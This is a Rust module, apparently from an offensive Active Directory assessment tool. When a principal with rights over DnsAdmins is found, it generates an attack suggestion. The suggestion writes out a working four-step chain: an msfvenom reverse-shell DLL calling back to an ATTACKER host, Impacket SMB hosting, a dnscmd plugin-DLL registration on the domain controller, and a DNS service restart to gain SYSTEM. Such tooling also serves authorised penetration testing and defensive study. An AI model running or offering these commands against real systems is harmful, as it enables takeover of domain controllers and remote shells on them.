use super::*;

pub(super) fn append(result: &ScanResult, dc: &str, suggestions: &mut Vec<AttackSuggestion>) {
    // DnsAdmins -> DLL injection via DNS service (SYSTEM on DC)
    let dns_admins: Vec<_> = result
        .dangerous_rights
        .iter()
        .filter(|r| r.target == "DnsAdmins")
        .collect();
    if !dns_admins.is_empty() {
        let member = &dns_admins[0].subject;
        suggestions.push(AttackSuggestion {
            id:       "dnsadmins-dll",
            title:    "DnsAdmins member - DLL injection via DNS service",
            severity: "CRITICAL",
            tool:     "dnscmd / msfvenom",
            command:  format!(
                "# Step 1: Create reverse shell DLL\nmsfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f dll > evil.dll\n\
                # Step 2: Host via SMB (Impacket)\npython3 -m impacket.smbserver SHARE /path/to/\n\
                # Step 3: Set plugin DLL (requires DnsAdmins rights) - as {member}\ndnscmd {dc} /config /serverlevelplugindll \\\\\\\\ATTACKER\\\\SHARE\\\\evil.dll\n\
                # Step 4: Restart DNS service\nsc.exe \\\\{dc} stop dns && sc.exe \\\\{dc} start dns",
                member = member, dc = dc
            ),
            why:      format!("'{}' is in DnsAdmins - DNS service loads the DLL as SYSTEM on restart", member),
        });
    }
}
